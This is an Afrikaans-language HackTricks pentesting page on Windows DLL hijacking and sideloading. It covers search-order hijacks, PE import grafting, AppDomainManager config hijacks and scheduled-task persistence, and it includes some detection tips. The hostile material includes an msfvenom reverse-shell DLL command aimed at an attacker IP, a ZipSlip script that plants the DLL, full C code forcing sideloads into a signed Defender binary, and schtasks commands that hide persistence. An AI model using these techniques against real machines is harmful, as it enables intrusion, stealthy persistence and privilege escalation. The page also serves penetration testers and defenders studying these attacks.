# <span class="translation-source-anchor" id="dll-hijacking"></span>DLL-kaping

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

DLL-kaping behels dat ’n vertroude toepassing gemanipuleer word om ’n kwaadwillige DLL te laai. Hierdie term omvat verskeie taktieke, soos **DLL-nabootsing, -inspuiting en -sylaai**. Dit word hoofsaaklik gebruik vir kode-uitvoering en om volharding te bewerkstellig, en minder algemeen vir voorregte-eskalasie. Hoewel die fokus hier op eskalasie val, bly die kapingsmetode dieselfde ongeag die doel.

### <span class="translation-source-anchor" id="common-techniques"></span>Algemene tegnieke

Verskeie metodes word vir DLL-kaping gebruik; hoe doeltreffend elkeen is, hang af van die toepassing se DLL-laaistrategie:<sup>[[4]](#references)</sup>

1. **DLL-vervanging**: Vervang ’n egte DLL met ’n kwaadwillige een, en gebruik opsioneel DLL-instaanbediening om die oorspronklike DLL se funksionaliteit te behou.
2. **DLL-kaping van soekvolgorde**: Plaas die kwaadwillige DLL in ’n soekpad vóór die wettige een en buit die toepassing se soekpatroon uit.
3. **Spook-DLL-kaping**: Skep ’n kwaadwillige DLL wat die toepassing sal laai omdat dit dink dis ’n vereiste DLL wat nie bestaan nie.
4. **DLL-herleiding**: Verander soekparameters soos `%PATH%` of `.exe.manifest` / `.exe.local`-lêers om die toepassing na die kwaadwillige DLL te herlei.
5. **WinSxS-DLL-vervanging**: Vervang die wettige DLL met ’n kwaadwillige eweknie in die WinSxS-gids; hierdie metode word dikwels met DLL-sylaai geassosieer.
6. **DLL-kaping via relatiewe pad**: Plaas die kwaadwillige DLL in ’n gebruikerbeheerde gids saam met die gekopieerde toepassing; dit herinner aan Binêre instaanbedieningsuitvoeringstegnieke.

’n Toepassing kan ook sy **eie DLL-laaier** implementeer. ’n Bevoorregte proses kan ’n kindgids soos `Libraries` of `Plugins` deursoek en ’n gekose DLL aan ’n helper deurgee, onafhanklik van die normale Windows-DLL-soekvolgorde. As ’n ander rekening lêers in presies daardie gids kan skep, beskou dit as ’n leidraad vir ondersoek: bevestig die prosesidentiteit, die gids se effektiewe ACL, die lêerseleksiereël en ’n bereikbare laaibewerking. ’n Skryfbare gids langs ’n uitvoerbare lêer bewys nie dat die proses DLL’s daaruit laai nie.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>PE-invoergrafting ná installasie

Klassieke sylaai laat die vertroude PE onveranderd en wen die DLL-naamresolusie. **Invoergrafting** verander daarenteen ’n PE wat reeds deur die vertroude program gelaai is. Die aanvaller voeg ’n invoerbeskrywer en die gepaardgaande opsoek-/IAT-inskrywings vir ’n DLL onder die aanvaller se beheer by. Wanneer Windows daardie afhanklikheid rekursief oplos, karteer dit die bygevoegde DLL en voer sy inisialiseringskode binne die andersins wettige proses uit. Dit is ’n PE-wysiging op skyf, nie dieselfde bewerking as om ’n lewendige IAT-funksiewyser met ’n looptydhaak te vervang nie.<sup>[[31]](#references)[[32]](#references)</sup>

Die gewysigde PE kan ’n tussenliggende verskaffer-DLL wees, eerder as die uitvoerbare lêer wat deur die gebruiker of Taakskeduleerder geloods word. ’n Herbruikbare ketting is:<sup>[[32]](#references)</sup>

1. Kopieer die wettige uitvoerbare lêer en sy afhanklikhede na ’n gids onder die aanvaller se beheer.
2. Verander een afhanklikheid se invoerstrukture sodat dit na die kwaadwillige DLL verwys, terwyl die afhanklikheid se verwagte uitvoere en normale gedrag behoue bly.
3. Stel ’n outomatiese begin of geskeduleerde taak op om die wettige uitvoerbare lêer te begin. Die laaier karteer die gewysigde afhanklikheid en daarna die nuut ingevoerde DLL. Sien [Voorregverhoging met Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) vir die opsomming van take.
4. Vermy duur bewerkings in `DllMain`; die waargenome laaier het ’n werkerskryfdraad geskep en die gefaseerde dekripsie daar voortgesit.

Dit verskil van ’n verskafferkantse voorsieningskettingkompromie wanneer die verskafferpakket skoon is en die invoerwysiging ná installasie plaasvind. Triageer elke module in die gefaseerde gids, nie net die gasheer-EXE nie: vergelyk afhanklikheidinvoerlyste en hutswaardes met ’n bekende goeie installasie, verifieer handtekeninge en ondersoek verskafferbinaries wat vanaf onverwagte skryfbare liggings, soos `C:\ProgramData`, begin word. ’n Geskeduleerde taak wat na ’n gekopieerde omvalverslaggewer of opdateringsprogram in so ’n gids wys, is ’n besonder nuttige ondersoekingspunt.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>AppDomainManager-kaping (`<exe>.config` + aanvaller-samestelling)

Klassieke DLL-sylaai is nie die enigste manier om ’n vertroude **.NET Framework** -proses aanvallerkode te laat laai nie. As die teikenuitvoerbare lêer ’n **bestuurde** toepassing is, raadpleeg die CLR ook ’n **toepassingskonfigurasielêer** met die naam van die uitvoerbare lêer (byvoorbeeld `Setup.exe.config`). Daardie lêer kan ’n pasgemaakte **AppDomainManager** definieer. As die konfigurasie na ’n aanvallerbeheerde samestelling wys wat langs die EXE geplaas is, laai die CLR dit **voordat die toepassing se normale kodepad begin** en voer dit binne die vertroude proses uit.<sup>[[24]](#references)</sup>

Volgens Microsoft se .NET Framework-konfigurasieskema moet beide `<appDomainManagerAssembly>` en `<appDomainManagerType>` teenwoordig wees voordat die pasgemaakte bestuurder gebruik word.<sup>[[16]](#references)[[17]](#references)</sup>

Minimale konfigurasie:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Minimale bestuurder:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Praktiese notas:
- Dit is **spesifiek vir .NET Framework** -tegnieke. Dit berus op die ontleding van CLR-konfigurasie, nie op die soekvolgorde vir Win32-DLL’s nie.
- Die gasheer moet werklik ’n **bestuurde EXE** wees. Vinnige triage: `sigcheck -m target.exe`, `corflags target.exe`, of kyk vir die **CLR Runtime Header** in PE-metadata.
- Die konfigurasielêernaam moet presies met die uitvoerbare lêernaam ooreenstem (`<binary>.config`) en is gewoonlik **langs die EXE**.
- Dit is nuttig met **ondertekende Microsoft-/verskafferbinaries** , omdat die vertroude EXE onaangeraak bly terwyl die kwaadwillige bestuurde samestelling binne die proses uitgevoer word.
- As jy reeds ’n skryfbare installerings-/opdateringsgids het, kan AppDomainManager-kaping as die **eerste stadium** gebruik word, gevolg deur klassieke DLL-sylaai of reflektiewe laai vir latere stadiums.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Ondertekende AppDomainManager-tipe as ’n konfigurasielêer-gadget

Die gewone AppDomainManager-konfigurasiekaping hierbo verwys na ’n aanvaller-samestelling. ’n Ander .NET Framework-roete gebruik ’n **ondertekende samestelling**, wat langs die gasheer geplaas word of andersins opgespoor kan word, en waarvan die bestuurdertipe aanvallerbeheerde bylêerdata lees. Die aanvaller benodig steeds beheer oor die bestuurde gasheer se aangrensende `.exe.config` en die sekondêre lêers; ’n handtekening op die gekose samestelling maak nie die konfigurasie-invoer daarvan veilig nie. Die konfigurasiemeganisme is gevestigde AppDomainManager-gedrag, terwyl die kettingvorming met ’n ondertekende tipe hieronder in die NetamLoader-ontleding waargeneem is.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

In daardie ketting kies die konfigurasie `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` uit `Microsoft.HostIntegration.Connectors`. Die inisialisering daarvan soek na `fabric.config` in die toepassingsgids. ’n `customType`-inskrywing benoem `System.Resources.ResXResourceSet` en voorsien `Resources.resx` as die konstruktorargument, waardeur ’n hulpbronontleder bereik word sonder om ’n aanvallergeboude bestuurder-DLL saam te lewer. Dit vereis dat die AppFabric-verwante ondertekende samestelling en die benoemde raamwerkklasse op die teiken opgelos kan word; dit is nie ’n universele eienskap van enige bestuurde EXE nie.<sup>[[35]](#references)</sup> ’n Gekonfigureerde AppDomainManager vereis ook ’n toepassing met volle vertroue; anders gooi die CLR `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Die inhoud van `Resources.resx` is die deserialiseringspunt, nie bloot ’n datalêer nie; sien [RESX na BinaryFormatter en XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). In die gerapporteerde stadium het die XAML-laaier ook sy AES-sleutel afgelei van die SHA-256-hash van die **kleinletterweergawe van die volledige gasheeropdragreël** en die eerste 16 grepe van die gedekodeerde blob as sy IV gebruik. As die lêers dus met ’n ander opdragreël herhaal word, misluk dekripsie voordat die volgende XAML gelaai word.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager as aflaaier + geskeduleerde-taak-laaiprogram

’n Praktiese indringingspatroon is om die vertroude bestuurde EXE met sowel ’n kwaadwillige `*.config` as ’n kwaadwillige AppDomainManager-DLL te koppel wat slegs as ’n **klein laaiprogram** optree:<sup>[[25]](#references)</sup>

1. Die gebruiker begin ’n ondertekende .NET-installeerder of -opdateringsprogram vanaf ’n geloofwaardige ligging soos `%USERPROFILE%\Downloads`.
2. Die aangrensende konfigurasie veroorsaak dat die CLR die aanvallersamestelling laai **voordat** die wettige programlogika begin.
3. Die kwaadwillige bestuurder voer ’n **padhek** uit (byvoorbeeld, gaan slegs voort as die gasheer-EXE vanaf `Downloads` loop, en laat die tweede stadium slegs vanaf `%LOCALAPPDATA%` loop).
4. As die kontrole slaag, laai dit die werklike loonvrag af na ’n pad waarheen die gebruiker kan skryf, soos `%LOCALAPPDATA%\PerfWatson2.exe`, en stel volharding in met ’n geskeduleerde taak.

Waarom hierdie variant saak maak:
- Die ondertekende gasheer-EXE bly onveranderd, dus kan triage wat net die hoofbinêre lêer se hash nagaan, die inbreuk mis.
- Eenvoudige **padgebaseerde teen-analise** is algemeen: om die ZIP/EXE/DLL-trio na Desktop, Temp of ’n sandputpad te verskuif, kan die ketting doelbewus laat misluk.
- Die AppDomainManager-DLL in die eerste stadium kan klein en onopvallend bly terwyl die werklike inplanting later afgelaai word.

Minimale voorbeeld van volharding wat dikwels met hierdie patroon gesien word:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` beteken **hoogste beskikbare** vir daardie gebruiker/sessie; op sigself waarborg dit nie ’n opgradering na SYSTEM nie.
- Hierdie tegniek word dikwels beter gekategoriseer as **uitvoering/volharding via misbruik van .NET-konfigurasie** as klassieke kaping van die DLL-soekvolgorde weens ’n ontbrekende DLL, hoewel operateurs die twee gereeld saam skakel.

Bespeuringsleidrade:
- Ondertekende .NET-uitvoerbare lêers wat begin word vanaf **ZIP-uitpakpaaie**, `Downloads`, `%TEMP%` of ander vouers waarheen gebruikers kan skryf, met ’n **saamgeplaaste** `<exe>.config`.
- Nuwe geskeduleerde take waarvan die aksie na `%LOCALAPPDATA%`, `%APPDATA%` of `Downloads` wys en waarvan die name dié van blaaier-/verskafferopdaterings naboots.
- Kortstondige bestuurde bootstrap-prosesse wat onmiddellik nog ’n EXE aflaai en dan `schtasks.exe` laat begin.
- Voorbeelde wat vroeg afsluit tensy die uitvoerbare lêer se pad ooreenstem met ’n verwagte gebruikersprofielgids.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Kaping van ’n bestaande geskeduleerde taak om die sideload-ketting weer te begin

Moenie vir volharding net soek na **die skep van ’n nuwe taak** nie. Sommige indringingsgroepe wag totdat ’n wettige installeerder ’n **normale opdateringstaak** skep en **herskryf dan die taakaksie** , sodat die bestaande naam, outeur en sneller vir verdedigers bekend bly.

Herbruikbare werkvloei:
1. Installeer/voer die wettige sagteware uit en identifiseer die taak wat dit gewoonlik skep.
2. Voer die taak se XML uit en let op die huidige `<Exec><Command>` / `<Arguments>`-waardes.<sup>[[23]](#references)</sup>
3. Vervang slegs die aksie sodat die taak jou **vertroude gasheer-EXE** vanuit ’n skêrgids skryfbaar deur die gebruiker begin; dié laai dan die werklike loonvrag via sideloading of AppDomain.
4. Registreer dieselfde taaknaam weer in plaas daarvan om ’n nuwe, opvallende volhardingsartefak te skep.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Waarom dit meer diskreet is:
- Die taaknaam kan steeds wettig lyk (byvoorbeeld ’n verskafferopdatering).
- Die **Taakskeduleerder-diens** begin dit, dus sien ouer-/voorouerproses-validering dikwels die verwagte skeduleringsketting in plaas van `explorer.exe`.
- DFIR-spanne wat net vir **nuwe taakname** soek, kan ’n taak miskyk waarvan die registrasie reeds bestaan het, maar waarvan die aksie nou na `%LOCALAPPDATA%`, `%APPDATA%` of ’n ander aanvallerbeheerde pad wys.

Vinnige soekwenke:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Vergelyk die XML van `C:\Windows\System32\Tasks\*` en die `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*`-metadata met ’n basislyn.
- Stel ’n waarskuwing op wanneer ’n **opdateringstaak wat na ’n verskaffer lyk** vanuit **gidse skryfbaar deur die gebruiker** uitgevoer word of ’n .NET-EXE met ’n langsaan geleë `*.config`-lêer begin.

> [!TIP]
> Vir ’n stap-vir-stap-ketting wat HTML-stadiëring, AES-CTR-konfigurasies en .NET-inplantings bo-op DLL-sideloading stapel, kyk na die werkvloei hieronder.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Koppel ’n gesideloadde stadium aan die diens se opdragreël

’n Gesideloadde DLL kan meer vereis as net die verwagte gasheer-EXE- en DLL-naam. Mandiant het ’n laaier beskryf wat loonvragdekripsie aan ’n opdragreëlargument en die naam van sy gasheertoepassing koppel.<sup>[[33]](#references)</sup> In ’n latere ketting wat deur ’n diens ondersteun is, het ’n gekopieerde wettige gasheer ’n aangrensende `mscoree.dll` gelaai, wat `LockClrVersion` uitgevoer het en sy ingebedde stadium eers gedekripteer het nadat ’n AES-128-sleutel uit die diensargument en die basisnaam van die gasheertoepassing afgelei is. Elke invoer is tot 16 grepe afgekap of met NUL-grepe aangevul; die greep-vir-greep-sleutel was `argument XOR embedded_key XOR executable_basename`, waarna die loonvrag met AES-CBC sonder aanvulling gedekripteer is. As die gasheer hernoem word of sonder die verwagte argument begin word, verander die sleutel en kan hierdie stadium nie dekripteer nie, selfs al laai die DLL steeds. Behou die presiese opdragreëlargument en basisnaam wanneer jy hierdie variant reproduseer of ontleed.<sup>[[34]](#references)</sup>

Dit is ’n **loonhek bo-op gewone DLL-sylaaiing**, nie ’n nuwe DLL-soekordereël of op sigself ’n voorregeskaleringsprimitief nie. Die diens se sekuriteitskonteks bepaal die uiteindelike voorregvlak. Die [GitHub-kwessie-/lêer-C2-werkvloei](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) dokumenteer die latere vervoer apart.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Vind ontbrekende DLL’s

Die algemeenste manier om ontbrekende DLL’e binne ’n stelsel te vind, is om [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) van Sysinternals af te laat loop en **die volgende 2 filters** **in te stel** :

![Algemene tegnieke - Vind ontbrekende DLL’s: Die algemeenste manier om ontbrekende DLL’s binne ’n stelsel te vind, is om procmon van Sysinternals af te laat loop en die volgende 2 filters in te stel](<../../../images/image (961).png>)

![Algemene tegnieke - Vind ontbrekende DLL’s: Die algemeenste manier om ontbrekende DLL’s binne ’n stelsel te vind, is om procmon van Sysinternals af te laat loop en die volgende 2 filters in te stel](<../../../images/image (230).png>)

en wys net die **Lêerstelselaktiwiteit**:

![Algemene tegnieke - Vind ontbrekende DLL’s: en wys net die lêerstelselaktiwiteit](<../../../images/image (153).png>)

As jy **ontbrekende DLL’s in die algemeen** soek, **laat** jy dit vir ’n paar **sekondes** loop.\
As jy ’n **ontbrekende DLL binne ’n spesifieke uitvoerbare lêer** soek, stel ’n ander filter in, soos **"Process Name" "contains" `<exec name>`**, voer dit uit en stop die vaslegging van gebeurtenisse.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Ontginning van ontbrekende DLL’s

Om voorregte te eskaleer, soek ’n **DLL wat ’n bevoorregte proses probeer laai** vanaf ’n plek waarna jy kan skryf. Dit kan gebeur wanneer jy beheer oor ’n gids het wat voor die gids met die wettige DLL deursoek word, of wanneer die aangevraagde DLL nie bestaan nie en jy na een van die deursoekte gidse kan skryf.

### <span class="translation-source-anchor" id="dll-search-order"></span>DLL-soekvolgorde

**In die** [**Microsoft-dokumentasie**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **kan jy vind hoe DLL’s spesifiek gelaai word.**

**Windows-toepassings** soek na DLL’s deur ’n stel **vooraf bepaalde soekpaaie** in ’n bepaalde volgorde te volg. DLL-kaping ontstaan wanneer ’n kwaadwillige DLL strategies in een van hierdie gidse geplaas word, sodat dit voor die egte DLL gelaai word. ’n Oplossing om dit te voorkom, is om te verseker dat die toepassing absolute paaie gebruik wanneer daar na die DLL’s verwys word wat dit benodig.

Hieronder kan jy die **DLL-soekvolgorde op 32-bis** -stelsels sien:

1. Die gids waaruit die toepassing gelaai is.
2. Die stelselgids. Gebruik die [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya)-funksie om die pad na hierdie gids te kry.(_C:\Windows\System32_)
3. Die 16-bis-stelselgids. Daar is geen funksie wat die pad na hierdie gids verkry nie, maar daar word wel daarna gesoek. (_C:\Windows\System_)
4. Die Windows-gids. Gebruik die [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya)-funksie om die pad na hierdie gids te kry.
   1. (_C:\Windows_)
5. Die huidige gids.
6. Die gidse wat in die PATH-omgewingsveranderlike gelys word. Let daarop dat dit nie die pad per toepassing insluit wat deur die **App Paths** -registersleutel gespesifiseer word nie. Die **App Paths** -sleutel word nie gebruik wanneer die DLL-soekpad bepaal word nie.

Dit is die **verstek** -soekvolgorde wanneer **SafeDllSearchMode** geaktiveer is. Wanneer dit gedeaktiveer is, skuif die huidige gids op na die tweede plek. Om hierdie kenmerk te deaktiveer, skep die registerwaarde **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** en stel dit op 0 (by verstek is dit geaktiveer).

As die funksie [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) met **LOAD_WITH_ALTERED_SEARCH_PATH** aangeroep word, begin die soektog in die gids van die uitvoerbare module wat **LoadLibraryEx** laai.

Laastens kan ’n DLL volgens ’n absolute pad eerder as volgens naam gelaai word. In daardie geval soek Windows net op daardie pad na die DLL self; afhanklikhede waarna volgens naam verwys word, volg steeds die toepaslike soekvolgorde.

Daar is ander maniere om die soekvolgorde te verander, maar ek gaan dit nie hier verduidelik nie.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Ketting van ’n arbitrêre lêerskryfbewerking aan ’n kaping met ’n ontbrekende DLL

**Verwante tegniek:** [omskakeling van ’n koppelpunt, beheer deur ’n oplock, teen bevoorregte remediëring](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Gebruik **ProcMon** -filters (`Process Name` = teiken-EXE, `Path` eindig op `.dll`, `Result` = `NAME NOT FOUND`) om DLL-name te versamel waarna die proses soek maar wat dit nie kan vind nie.<sup>[[14]](#references)</sup>
2. As die binêre lêer volgens ’n **skedule/diens** loop, sal ’n DLL met een van daardie name in die **toepassingsgids** (soekvolgorde-inskrywing #1) gelaai word wanneer dit volgende keer uitgevoer word. In een geval met ’n .NET-skandeerder het die proses na `hostfxr.dll` in `C:\samples\app\` gesoek voordat dit die werklike kopie van `C:\Program Files\dotnet\fxr\...` gelaai het.
3. Bou ’n loonvrag-DLL (bv. ’n omgekeerde dop) met enige uitvoerfunksie: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. As jou primitief ’n **arbitrêre skryfbewerking in ZipSlip-styl** is, skep ’n ZIP waarvan ’n inskrywing buite die onttrekkingsgids beland, sodat die DLL in die toepassing se gids geplaas word:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Lewer die argief by die dopgehoude inkassie/gedeelde vouer af; wanneer die geskeduleerde taak die proses weer begin, laai dit die kwaadwillige DLL en voer jou kode as die diensrekening uit.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Konfigurasiegedrewe plasing in ’n DLL-syladinggids

’n **batekonfigurasie** wat op afstand verkry word, en nie net ’n manifes vir ’n uitvoerbare opdatering nie, kan bepaal waar ’n kliënt afgelaaide lêers stoor. In geaffekteerde Windows-weergawes van Sogou Input Method voor 16.10 het `SGTool.exe --appid=scdreg -update` konfigurasie vir ikone van handelsmerkwoordeboeke oor HTTP verkry. Die antwoord het AES-256-CBC gebruik met ’n sleutel en IV wat in `SGTool.exe` ingebed was, dus het enkripsie nie die bediener geverifieer nie. ’n Aanvaller wat DNS-resolusie of die HTTP-antwoord beheer, kon ’n vervangende geënkripteerde konfigurasie verskaf. Die aflaai-URL’s, ooreenstemmende `md5`-waardes en `icon`-bestemmingsvelde kon saam verander word; die kontrolesom het die lêers wat die aanvaller gekies het, bekragtig eerder as hul oorsprong by die verskaffer.<sup>[[36]](#references)</sup>

Volg die **konfigurasieveld → gestoorde lêer → uitvoeringssneller**. In hierdie geval het die vervalste ikooninskrywings ’n ondertekende uitvoerbare lêer as `\SogouInput\Components\SogouComMgr.exe` en ’n DLL as `\SogouInput\Components\libcef.dll` gestoor. ’n Latere komponentinstallasie of -laai het die vervangde bestuurder geloods, wat die aangrensende DLL gelaai het. Alternatiewelik kon die wettige bestuurder die opgevoerde helperuitvoerbare lêer vanuit ’n weergawebeheerde `\Components\biz_center\<version_number>\`-gids loods wanneer `-invoke BizCenterComBundle BizCenterCom` hanteer word; die helper het toe die aangrensende DLL sy-gelaai. Hierdie roetes kan nie gelyktydig gebruik word nie: die eerste vervang die bestuurder wat vir die tweede nodig is. Albei kan die toepassing ontwrig, en ’n nuwe komponentweergawe kan die opgevoerde weergawebeheerde gids omseil. Uitvoering vind binne die komponent se konteks plaas, nie vanselfsprekend met verhoogde regte nie. Sien [kaping van outomatiese opdaterings](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system) vir die verwante grens van ongeverifieerde metadata/tjeksomme.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Dwing sy-laai af via RTL_USER_PROCESS_PARAMETERS.DllPath

’n Gevorderde manier om die DLL-soekpad van ’n nuutgeskepte proses deterministies te beïnvloed, is om die DllPath-veld in RTL_USER_PROCESS_PARAMETERS in te stel wanneer die proses met ntdll se inheemse API’s geskep word. Deur hier ’n gids te verskaf wat deur ’n aanvaller beheer word, kan ’n teikenproses wat ’n ingevoerde DLL volgens naam opspoor (geen absolute pad nie en sonder die veilige laaivlae), gedwing word om ’n kwaadwillige DLL uit daardie gids te laai.

Kernidee
- Bou die prosesparameters met RtlCreateProcessParametersEx en verskaf ’n pasgemaakte DllPath wat na jou beheerde vouer wys (bv. die gids waar jou aflaaier/uitpakker geleë is).
- Skep die proses met RtlCreateUserProcess. Wanneer die teikenbinêre lêer ’n DLL volgens naam opspoor, sal die laaier hierdie verskafte DllPath tydens die resolusie raadpleeg, wat betroubare sy-laai moontlik maak, selfs wanneer die kwaadwillige DLL nie langs die teiken-EXE geleë is nie.

Notes/limitations
- Dit raak die kinderproses wat geskep word; dit verskil van SetDllDirectory, wat slegs die huidige proses raak.
- Die teiken moet ’n DLL volgens naam invoer of met LoadLibrary laai (geen absolute pad nie en sonder LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLL’s en hardgekodeerde absolute paaie kan nie gekaap word nie. Aangestuurde uitvoere en SxS kan die voorkeurvolgorde verander.

Minimale C-voorbeeld (ntdll, wye stringe, vereenvoudigde fouthantering):

<details>
<summary>Volledige C-voorbeeld: dwing DLL-sy-laai af via RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Voorbeeld van operasionele gebruik
- Plaas ’n kwaadwillige xmllite.dll (wat die vereiste funksies uitvoer of as instaanbediener na die werklike een optree) in jou DllPath-gids.
- Loods ’n ondertekende binêre lêer waarvan bekend is dat dit xmllite.dll volgens naam soek, met behulp van die bogenoemde tegniek. Die laaier los die invoer op via die verskafte DllPath en sy-laai jou DLL.

Hierdie tegniek is in die praktyk waargeneem om meerstadium-sy-laaikettings aan te dryf: ’n aanvanklike lanseerder laat ’n helper-DLL neer, wat dan ’n Microsoft-ondertekende, kaapbare binêre lêer met ’n pasgemaakte DllPath voortbring om die aanvaller se DLL uit ’n opvoeringsgids te laai.<sup>[[6]](#references)</sup>


